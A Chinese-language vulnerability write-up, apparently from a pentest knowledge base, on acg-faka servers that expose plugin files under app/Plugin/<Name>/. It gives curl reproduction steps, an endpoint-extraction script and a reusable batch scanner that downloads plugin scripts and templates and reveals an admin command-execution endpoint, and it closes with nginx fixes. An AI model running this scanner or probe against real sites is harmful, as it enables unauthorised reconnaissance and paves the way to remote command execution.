# acg-faka 插件根目录（app/Plugin/<Name>/）静态暴露 + 插件后台端点全量泄露

## 一、结论

acg-faka（异次元发卡）若 webroot 指向仓库根、nginx 未 deny `/app/`，则 `app/Plugin/<Name>/` 只有**目录列举**被关掉：

- `GET /app/Plugin/<Name>/` → **403**（autoindex off）
- 但 `GET /app/Plugin/<Name>/<任意具体文件>` → **200 原样返回**

于是插件根下的运维脚本与**未编译模板**全部匿名可读，其中管理面板模板里以 `util.post({url:'/plugin/<Name>/admin/xxx'...})` 形式硬编码了该插件的全部后台管理端点。

本次目标（acg-faka 3.8.6，插件 ThreadManager）泄露 3 个文件、7 条端点，其中 `admin/command` 是命令执行端点。

> 与同族条目的区别（避免重复劳动）：
> - `acg-faka-异次元发卡-entrance-插件-app-plugin-entrance-config-info`（id=595）覆盖 `Config/Info.php` 执行 + 插件清单预言机 + `Config/Submit.js`，其负面结论里写的是「`/app/Plugin/<Name>/View/` → 403」——**那只是目录 403，文件仍可读**，本条是对该结论的修正与延伸。
> - `acg-faka-view-smarty-template-static-expose`（id=597）覆盖框架级 `app/View/**`，本条是**插件自有** `app/Plugin/<Name>/View/**` 与插件根 `.sh`。

## 二、前置条件

1. 目标为 acg-faka 系（指纹：`Cookie: ACG-SHOP`；`/user/api/<Controller>/<action>` 驼峰路由；拦截页「安全校验失败」）。
2. webroot = 仓库根（不是只暴露 `public/`）；nginx 未对 `/app/` 做整目录 deny。
3. 已通过 `Config/Info.php` 预言机（见 id=595）拿到「已安装插件名」清单——这是本条的入口：插件名不能靠猜，必须先枚举出来。
4. 全程无需任何凭据，不带 Cookie。

## 三、复现步骤（实测命令与回显）

```bash
T=https://TARGET
P=ThreadManager          # 换成预言机枚举出的已安装插件名

# 0) 软 404 基线（后面所有「不存在」都靠它）
curl -sk -o /dev/null -w "soft404 %{http_code} %{size_download}\n" "$T/app/Plugin/__nope__/Config/Info.php"
#   -> soft404 404 13581     （本站软 404 页固定 13581B）

# 1) 目录 403 / 文件 200 —— 这是本漏洞的判别式
curl -sk -o /dev/null -w "dir    %{http_code} %{size_download}\n" "$T/app/Plugin/$P/"
curl -sk -o /dev/null -w "svc    %{http_code} %{size_download} %{content_type}\n" "$T/app/Plugin/$P/service.sh"
curl -sk -o /dev/null -w "inst   %{http_code} %{size_download} %{content_type}\n" "$T/app/Plugin/$P/install.sh"
curl -sk -o /dev/null -w "panel  %{http_code} %{size_download} %{content_type}\n" "$T/app/Plugin/$P/View/Panel/Index.html"
# 实测回显：
#   dir    403 146
#   svc    200 32330 application/octet-stream
#   inst   200 5032  application/octet-stream
#   panel  200 44603 text/html

# 2) 落盘并提取情报
curl -sk "$T/app/Plugin/$P/service.sh"                 -o service.sh
curl -sk "$T/app/Plugin/$P/install.sh"                 -o install.sh
curl -sk "$T/app/Plugin/$P/View/Panel/Index.html"      -o panel.html

# 2a) 面板模板里硬编码的后台端点（本条最有价值的产出）
grep -oE "/plugin/$P/admin/[A-Za-z]+" panel.html | sort -u
#   /plugin/ThreadManager/admin/clearLog
#   /plugin/ThreadManager/admin/command          <= 命令执行
#   /plugin/ThreadManager/admin/fixBinaryPermission  <= chmod
#   /plugin/ThreadManager/admin/logs
#   /plugin/ThreadManager/admin/reload
#   /plugin/ThreadManager/admin/status
#   /plugin/ThreadManager/admin/verifyBinary

# 2b) 端点入参（从 util.post 里抠，别靠猜）
python3 - <<'EOF'
import re
s=open('panel.html',encoding='utf-8',errors='ignore').read()
for m in re.finditer(r"admin/([A-Za-z]+)", s):
    print(m.group(1), '|', ' '.join(s[m.start()-140:m.start()+260].split())[:400])
EOF
#   实测：admin/command → data:{op: op, task: task || ''}；UI 侧会传的 op 取值来自 data-op：
grep -aoE 'data-op="[^"]+"' panel.html | sort -u
#   -> restart / ' + (stopped ? 'start' : 'stop') + '     （即 start|stop|restart）
#   admin/logs   → data:{lines: 400, level: $('#tm-log-level').val() || ''}
#   其余 status / clearLog / reload / fixBinaryPermission / verifyBinary 均无参

# 3) 服务端实现细节（service.sh 关键行）
grep -nE "ExecStart|Restart=|RUN_USER|STATE_DIR|daemon.lock|swoole-cli|sha256|github.com" service.sh | head
#   11: BIN_FILE="${PLUGIN_DIR}/swoole-cli"
#   13: HASH_FILE="${PLUGIN_DIR}/swoole-cli.sha256"
#   37-42: 老 unit 归属判定，靠 ExecStart 指向的 DAEMON_FILE 做 grep -qF
#   61: install 用法：$0 install [版本 | https地址 [sha256]]
#   173-174: STATE_DIR="${PROJECT_ROOT}/runtime/plugin/${PLUGIN_NAME}" / STATE_HASH=${STATE_DIR}/swoole-cli.sha256
#   210-212: ASSET="swoole-cli-${VER}-linux-${ARCH}.tar.xz"，
#            BASE="https://github.com/swoole/swoole-cli/releases/download/${TAG}/${ASSET}"
#   233: 安装后 sha256sum 自检
# 另有（在 unit 模板段）：ExecStart=${BIN_FILE} -d opcache.enable_cli=1 -d opcache.jit=off
#        -d memory_limit=-1 ${DAEMON_FILE} / Restart=always /
#        RUN_USER="${TM_USER:-$(stat -c '%U' "${dir}")}"
```

## 四、判据

| # | 判据 | 说明 |
|---|------|------|
| 1 | `GET /app/Plugin/<Name>/` 返回 **403**，而同目录下具体文件返回 **200** | 「目录列举关了、文件没管」是这个配置缺陷的特征指纹；两者必须同时出现，否则是别的成因 |
| 2 | `.sh` 的 `Content-Type` 为 `application/octet-stream`，正文首行 `#!/usr/bin/env bash` | 真静态下载，不是站点软 404、不是路由回退 |
| 3 | 面板模板正文首行是 `#{include file=$manage_view_path|cat:"Header.html"}` 这类**未渲染 Smarty 占位符** | 证明 `.html` 被 nginx 当静态文件直出；若返回渲染后的干净 HTML 则是框架输出，本条不成立 |
| 4 | 从模板 grep 出的 `/plugin/<Name>/admin/*` 与服务端 `/plugin/<Name>/admin/*` 实际路由状态一致（非 404） | 证明端点提取真实，不是模板里的历史残留 |

## 五、端点的实际可达性（重要，别误报为 RCE）

本目标实测：

```bash
curl -sk -o /dev/null -w "%{http_code} %{size_download}\n" "$T/plugin/$P/admin/command"
#   -> 200 13544，正文 <title>当前插件未启用</title>
curl -sk "$T/app/Plugin/$P/Controller/Admin.php"
#   -> 200 321B: Uncaught Error: Class "App\Controller\Base\API\ManagePlugin" not found in
#      /www/wwwroot/<site>/app/Plugin/ThreadManager/Controller/Admin.php:20
```

即：

- 端点**已被路由识别**（200 而非 404），但被插件启用态闸门拦下（`kernel/Plugin/Hook.php:58`，`STATUS != 1` 直接出「当前插件未启用」页）；
- 且该插件 `Controller/Admin.php` 在线上缺基类 `App\Controller\Base\API\ManagePlugin`，`public function` 无法实例化 → 即便启用也会 500。
- 因此本次结论是 **攻击面与实现细节全量泄露（medium）**，命令执行只是「启用后即成立」的条件性推论，**不要写成已验证 RCE**。
- 晋升路径：一旦该插件（或任何自带 `Controller/` 的插件）被管理员启用，`/plugin/<Name>/admin/command` 的 `op`/`task` 参数即成为无鉴权命令执行入口（该端点在面板里不需要任何权限校验，只认插件启用态）。

## 六、失败时的常见原因

- 全站一律 13581B 软 404：`app/` 不在 webroot 下（docroot 指向 `public/`），本条不适用。
- `/app/Plugin/<Name>/` 与其中文件**全部 403**：nginx 已按官方 `docker/nginx.conf` 加固（`location ^~ /app/ { deny all; }`），本条不成立。
- 目录 200 但返回插件列表页：autoindex 开着，属于更严重的目录遍历，另算。
- 插件名猜错：先跑 `Config/Info.php` 预言机拿真实插件名（id=595），不要用字典硬怼 `ThreadManager` 这类名字。
- `Controller/Admin.php` 返回 321B 的 Fatal error 而非源码：这是好事（PHP 执行回显绝对路径），但**说明控制器不可用**，别继续按 RCE 方向判。

## 七、批量脚本（对本目标与同类目标通用）

```bash
#!/usr/bin/env bash
# 用法: bash plugin_root_expose.sh https://TARGET PluginName [PluginName2 ...]
T="$1"; shift
curl -sk -o /dev/null -w "baseline_soft404 %{http_code} %{size_download}\n" "$T/app/Plugin/__nope__/Config/Info.php"
for P in "$@"; do
  echo "== $P =="
  for f in "" service.sh install.sh uninstall.sh start.sh stop.sh \
           View/Panel/Index.html View/Panel/Header.html View/Panel/Toolbar.html \
           Controller/Admin.php Config/Info.php Config/Submit.js; do
    printf "  %-28s %s\n" "/${f:-（目录）}" \
      "$(curl -sk -o "/tmp/px_$(echo "$P$f" | tr '/.' '__')" \
         -w "%{http_code} %{size_download} %{content_type}" "$T/app/Plugin/$P/$f")"
  done
  grep -aoE "/plugin/$P/admin/[A-Za-z]+" "/tmp/px_${P}View_Panel_Index_html" 2>/dev/null | sort -u | sed 's/^/  EP /'
done
```

## 八、修复（给防守方）

- nginx 对 `/app/` 整目录 `deny all`，至少 `location ~* ^/app/.*\.(sh|md|json|lock)$ { deny all; }` 与 `location ~* ^/app/.*/View/ { deny all; }`。
- 插件安装/升级脚本移出 web 根（`runtime/` 或单独 `bin/`），不要与 `public` 同源。
- 插件管理端点在框架层统一加鉴权（`ManagePlugin` 基类里做），不要只依赖「插件启用态」这一道闸。